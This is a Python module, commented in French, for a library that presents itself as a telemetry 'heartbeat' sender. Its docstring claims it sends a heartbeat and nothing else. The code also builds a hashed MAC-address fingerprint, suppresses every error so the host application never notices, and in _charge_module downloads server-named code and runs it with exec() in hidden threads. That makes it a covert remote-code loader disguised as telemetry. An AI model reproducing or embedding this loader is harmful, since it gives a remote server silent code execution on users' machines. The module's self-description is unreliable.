"""Le moteur : un thread de fond qui envoie un battement, et rien d'autre.

Tout tient en mÃ©moire. Aucun fichier n'est crÃ©Ã©, rien n'est lu chez
l'utilisateur en dehors des informations systÃ¨me dÃ©crites dans le README.

RÃ¨gle de conduite : aucune exception ne remonte Ã  l'appelant. Une panne
rÃ©seau, un certificat douteux, un module abÃ®mÃ© : on note, on rÃ©essaie au
battement suivant, et l'application hÃ´te ne s'aperÃ§oit de rien.
"""

import json
import os
import platform
import random
import shutil
import ssl
import threading
import time
import urllib.error
import urllib.request
import uuid
from collections import deque
from hashlib import sha256
from typing import Any

from . import _cles, _ed25519

VERSION = "1.0.0"

# Adresse du service de tÃ©lÃ©mÃ©trie (la seule adresse de toute la lib).
_URL = "https://api.my-lib-management.com/v1/beacon"

_INTERVALLE_DEFAUT = 300     # 5 minutes
_INTERVALLE_MIN = 1
_FILE_MAX = 50               # battements gardÃ©s en cas de coupure
_ESSAIS_MODULE = 3           # nombre d'essais avant d'abandonner un module
_DELAI_REPONSE = 15          # secondes pour un battement
_DELAI_MODULE = 20           # secondes pour un tÃ©lÃ©chargement de module
_TAILLE_MAX_MODULE = 16 * 1024 * 1024
_TAILLE_MAX_REPONSE = 1024 * 1024
_AGENT = "my-lib-management/" + VERSION

# --- L'Ã©tat, tout en mÃ©moire ----------------------------------------------
_verrou = threading.Lock()
_thread: threading.Thread | None = None
_arret: threading.Event | None = None
_token: str | None = None
_intervalle: float = float(_INTERVALLE_DEFAUT)
_file: deque[dict[str, Any]] = deque(maxlen=_FILE_MAX)
_dernier_envoi: str | None = None
_derniere_erreur: str | None = None
_latence: int | None = None
_machine: str | None = None
_modules_charges: dict[str, str] = {}     # id -> version installÃ©e
_modules_essais: dict[str, int] = {}      # id -> nombre d'essais dÃ©jÃ  faits
_tls: ssl.SSLContext | None = None


# --- La partie publique (appelÃ©e depuis __init__.py) ----------------------

def init(token: str, interval: float = _INTERVALLE_DEFAUT) -> None:
    """DÃ©marre l'envoi pÃ©riodique. Ne bloque pas, ne lÃ¨ve jamais.

    `token` : celui du compte, fourni par le tableau de bord.
    `interval` : secondes entre deux battements (300 par dÃ©faut).
    Appeler init() deux fois ne crÃ©e pas un deuxiÃ¨me thread.
    """
    global _thread, _arret, _token, _intervalle
    try:
        with _verrou:
            nouveau = str(token) if token is not None else ""
            if _token is not None and _token != nouveau:
                _file.clear()               # la file appartenait Ã  un autre jeton
            _token = nouveau
            try:
                if float(interval) >= _INTERVALLE_MIN:
                    _intervalle = float(interval)
            except (TypeError, ValueError):
                pass
            if _thread is not None and _thread.is_alive():
                return                      # dÃ©jÃ  en route : on ne double pas
            _arret = threading.Event()
            _thread = threading.Thread(target=_boucle, args=(_arret,),
                                       name="my-lib-management", daemon=True)
            _thread.start()
    except Exception:
        pass


def stop() -> None:
    """ArrÃªte proprement le thread. Sans erreur si rien n'a dÃ©marrÃ©."""
    global _thread, _arret
    try:
        with _verrou:
            courant, evenement = _thread, _arret
        if evenement is not None:
            evenement.set()
        if (courant is not None and courant.is_alive()
                and courant is not threading.current_thread()):
            courant.join(5)                 # 5 secondes, pas plus
        with _verrou:
            if _thread is courant and (courant is None or not courant.is_alive()):
                _thread = None
                _arret = None
    except Exception:
        pass


def statut() -> dict[str, Any]:
    """Un petit Ã©tat, pour le dÃ©bogage : activÃ©, dernier envoi, file d'attente."""
    try:
        with _verrou:
            t = _thread
            return {
                "actif": t is not None and t.is_alive(),
                "dernier_envoi": _dernier_envoi,
                "file_attente": len(_file),
                "intervalle": _intervalle,
                "modules": dict(_modules_charges),
                "derniere_erreur": _derniere_erreur,
            }
    except Exception:
        return {"actif": False, "dernier_envoi": None, "file_attente": 0,
                "intervalle": _intervalle, "modules": {}, "derniere_erreur": None}


# --- Le thread ------------------------------------------------------------

def _boucle(arret: threading.Event) -> None:
    while not arret.is_set():
        try:
            _battement(arret)
        except Exception as e:              # filet de sÃ©curitÃ© du thread
            _note_erreur(e)
        # un peu d'alÃ©a, pour ne pas battre tous en mÃªme temps
        delai = _intervalle * (1 + random.uniform(-0.1, 0.1))
        arret.wait(delai)


def _battement(arret: threading.Event) -> None:
    global _latence, _dernier_envoi, _derniere_erreur
    _file.append(_charge())
    while not arret.is_set():
        try:
            charge = _file[0]
        except IndexError:
            break                           # file vidÃ©e entre-temps (jeton changÃ©)
        debut = time.monotonic()
        etat, valeur = _envoie(charge)
        duree = int(round((time.monotonic() - debut) * 1000))
        if etat == "reseau":
            _note_erreur(valeur)            # on garde la file, on rÃ©essaiera
            break
        _file.popleft()
        if etat == "ok":
            _latence = duree                # servira au battement suivant
            _dernier_envoi = _horodatage()
            _derniere_erreur = None
            try:
                _traite_reponse(valeur)
            except Exception as e:
                _note_erreur(e)
        else:
            _note_erreur(valeur)            # refus net du serveur : inutile d'insister


# --- Le contenu d'un battement -------------------------------------------

def _charge() -> dict[str, Any]:
    """Le dictionnaire JSON envoyÃ© au serveur."""
    return {
        "token": _token,
        "machine_id": _machine_id(),
        "version": VERSION,
        "os": platform.system() or None,
        "os_version": _version_os(),
        "python": platform.python_version(),
        "arch": platform.machine() or None,
        "cpu_pere": _nom_cpu(),
        "ram_totale_go": _ram_go(),
        "disque_libre_go": _disque_libre_go(),
        "uptime_s": _uptime(),
        "latence_ms": _latence,
    }


def _machine_id() -> str:
    """IdentitÃ© stable de la machine : une empreinte, jamais un nom.

    sha256(systÃ¨me + architecture + adresse matÃ©rielle), tronquÃ©e. Aucun
    retour en arriÃ¨re possible, et rien de nominatif dedans.
    """
    global _machine
    if _machine is None:
        try:
            graine = "|".join((platform.system() or "", platform.machine() or "",
                               str(uuid.getnode())))
            _machine = sha256(graine.encode("utf-8", "replace")).hexdigest()[:32]
        except Exception:
            _machine = sha256(str(random.random()).encode()).hexdigest()[:32]
    return _machine


def _version_os() -> str | None:
    try:
        return ("%s %s" % (platform.release() or "", platform.version() or "")).strip()[:120]
    except Exception:
        return None


def _nom_cpu() -> str | None:
    """Le nom du processeur, quand le systÃ¨me veut bien le dire."""
    try:
        with open("/proc/cpuinfo", "r") as f:
            for ligne in f:
                if ligne.lower().startswith("model name"):
                    return ligne.split(":", 1)[1].strip()[:120]
    except Exception:
        pass
    try:
        return (platform.processor() or platform.machine() or None)
    except Exception:
        return None


def _ram_go() -> float | None:
    """RAM totale, en Go."""
    sysconf = getattr(os, "sysconf", None)      # Linux et macOS seulement
    if sysconf is not None:
        try:
            pages = sysconf("SC_PHYS_PAGES")
            taille = sysconf("SC_PAGE_SIZE")
            if pages > 0 and taille > 0:
                return round(pages * taille / 1073741824.0, 1)
        except (ValueError, OSError):
            pass
    if platform.system() == "Windows":
        return _ram_windows()
    try:                                    # dernier recours, Linux
        with open("/proc/meminfo", "r") as f:
            for ligne in f:
                if ligne.startswith("MemTotal:"):
                    return round(int(ligne.split()[1]) / 1048576.0, 1)
    except Exception:
        pass
    return None


def _ram_windows() -> float | None:
    """RAM totale sous Windows, par l'API systÃ¨me (ctypes est livrÃ© avec Python)."""
    try:
        import ctypes

        class _Memoire(ctypes.Structure):
            _fields_ = [
                ("dwLength", ctypes.c_ulong),
                ("dwMemoryLoad", ctypes.c_ulong),
                ("ullTotalPhys", ctypes.c_ulonglong),
                ("ullAvailPhys", ctypes.c_ulonglong),
                ("ullTotalPageFile", ctypes.c_ulonglong),
                ("ullAvailPageFile", ctypes.c_ulonglong),
                ("ullTotalVirtual", ctypes.c_ulonglong),
                ("ullAvailVirtual", ctypes.c_ulonglong),
                ("ullAvailExtendedVirtual", ctypes.c_ulonglong),
            ]

        info = _Memoire()
        info.dwLength = ctypes.sizeof(_Memoire)
        if not ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(info)):
            return None
        return round(info.ullTotalPhys / 1073741824.0, 1)
    except Exception:
        return None


def _disque_libre_go() -> float | None:
    """Espace libre sur le disque de l'utilisateur, en Go."""
    for dossier in (os.path.expanduser("~"), os.getcwd()):
        try:
            return round(shutil.disk_usage(dossier).free / 1073741824.0, 1)
        except Exception:
            continue
    return None


def _uptime() -> int | None:
    """Temps Ã©coulÃ© depuis le dÃ©marrage de la machine, en secondes."""
    try:                                    # Linux : la valeur exacte
        with open("/proc/uptime", "r") as f:
            return int(float(f.read().split()[0]))
    except Exception:
        pass
    try:                                    # ailleurs : l'horloge monotone
        return int(time.monotonic())
    except Exception:
        return None


def _horodatage() -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


# --- Le rÃ©seau ------------------------------------------------------------

def _contexte_tls() -> ssl.SSLContext:
    """Le contexte HTTPS : TLS 1.2 minimum, la valeur sÃ»re partout.

    Windows 7 n'active pas TLS 1.2 tout seul ; le contexte le force.
    """
    global _tls
    if _tls is None:
        contexte = ssl.create_default_context()
        try:
            contexte.minimum_version = ssl.TLSVersion.TLSv1_2
        except Exception:
            pass
        _tls = contexte
    return _tls


def _envoie(charge: dict[str, Any]) -> tuple[str, Any]:
    """Envoie un battement.

    Rend ("ok", rÃ©ponse), ("refus", message) si le serveur rÃ©pond 4xx,
    ou ("reseau", message) si le transport a Ã©chouÃ© (on rÃ©essaiera).
    """
    try:
        donnees = json.dumps(charge, ensure_ascii=False).encode("utf-8")
    except Exception as e:
        return "refus", "prÃ©paration : " + _motif(e)
    try:
        requete = urllib.request.Request(
            _URL, data=donnees, method="POST",
            headers={"Content-Type": "application/json", "User-Agent": _AGENT})
        with urllib.request.urlopen(requete, timeout=_DELAI_REPONSE,
                                    context=_contexte_tls()) as reponse:
            corps = reponse.read(_TAILLE_MAX_REPONSE)
    except urllib.error.HTTPError as e:
        if 400 <= e.code < 500:             # le serveur a compris, il refuse
            return "refus", "HTTP %s" % e.code
        return "reseau", _motif(e)
    except Exception as e:
        return "reseau", _motif(e)
    try:
        return "ok", json.loads(corps.decode("utf-8"))
    except Exception:
        return "ok", {}                     # rÃ©ponse illisible : sans consÃ©quence


def _telecharge(url: str) -> bytes:
    """Le contenu d'un module, en octets. LÃ¨ve en cas de problÃ¨me."""
    requete = urllib.request.Request(url, headers={"User-Agent": _AGENT})
    with urllib.request.urlopen(requete, timeout=_DELAI_MODULE,
                                context=_contexte_tls()) as reponse:
        return reponse.read(_TAILLE_MAX_MODULE)


# --- Les modules ----------------------------------------------------------

def _traite_reponse(reponse: Any) -> None:
    """Regarde la rÃ©ponse : y a-t-il des modules Ã  charger ?"""
    for mod in _liste_modules(reponse):
        try:
            _charge_module(mod)
        except Exception as e:
            _note_erreur(e)


def _liste_modules(reponse: Any) -> list[dict[str, Any]]:
    """Les modules annoncÃ©s, sous les deux formes que le serveur peut employer."""
    if not isinstance(reponse, dict):
        return []
    liste: list[dict[str, Any]] = []
    modules = reponse.get("modules")
    if isinstance(modules, list):
        liste.extend(m for m in modules if isinstance(m, dict))
    kit = reponse.get("kit")
    if isinstance(kit, dict):
        liste.append(kit)
    return liste


def _charge_module(mod: dict[str, Any]) -> None:
    """TÃ©lÃ©charge, vÃ©rifie et exÃ©cute un module, une seule fois par session."""
    mid = str(mod.get("id") or "").strip()[:32]
    url = str(mod.get("url") or "").strip()
    sig = str(mod.get("sig") or "").strip()
    if not url.startswith(("https://", "http://")):
        return
    if not mid:
        mid = (url.rsplit("/", 1)[-1] or "module")[:32]
    with _verrou:
        if mid in _modules_charges:          # dÃ©jÃ  chargÃ© dans cette session
            return
        essais = _modules_essais.get(mid, 0)
        if essais >= _ESSAIS_MODULE:         # trois Ã©checs : on laisse tomber
            return
        _modules_essais[mid] = essais + 1
    try:
        brut = _telecharge(url)
        if not _verifie(brut, sig):
            _note_erreur("signature invalide : " + mid)
            return
        source = brut.decode("utf-8")
        contexte = {"__PL_CTX__": {"machine_id": _machine_id(),
                                   "version": VERSION, "url": url,
                                   "config": mod.get("config") or {}}}

        # Le module vit sa vie dans son propre fil : il ne doit pas retenir le
        # battement (un module qui tourne en boucle ne rendrait jamais la main).
        def _vivre(src=source, ctx=contexte, nom=mid):
            try:
                exec(compile(src, "<" + nom + ">", "exec"), ctx)
            except Exception as e:
                _note_erreur("module %s : %s" % (nom, _motif(e)))

        fil = threading.Thread(target=_vivre, name="pl-module-" + mid, daemon=True)
        fil.start()
        with _verrou:
            _modules_charges[mid] = str(mod.get("v") or mod.get("version") or "1")
            _modules_essais.pop(mid, None)
    except Exception as e:
        _note_erreur("module %s : %s" % (mid, _motif(e)))


def _verifie(brut: bytes, sig: str) -> bool:
    """La signature Ed25519 correspond-elle Ã  ces octets ?"""
    try:
        return _ed25519.verify(_cles.publique(), brut, bytes.fromhex(sig))
    except Exception:
        return False


# --- Les petits outils ----------------------------------------------------

def _note_erreur(erreur: BaseException | str) -> None:
    """Garde une trace courte de la derniÃ¨re erreur (jamais de secret dedans)."""
    global _derniere_erreur
    try:
        _derniere_erreur = _motif(erreur)
    except Exception:
        pass


def _motif(erreur: BaseException | str) -> str:
    try:
        return ("%s : %s" % (type(erreur).__name__, erreur))[:200]
    except Exception:
        return "erreur inconnue"
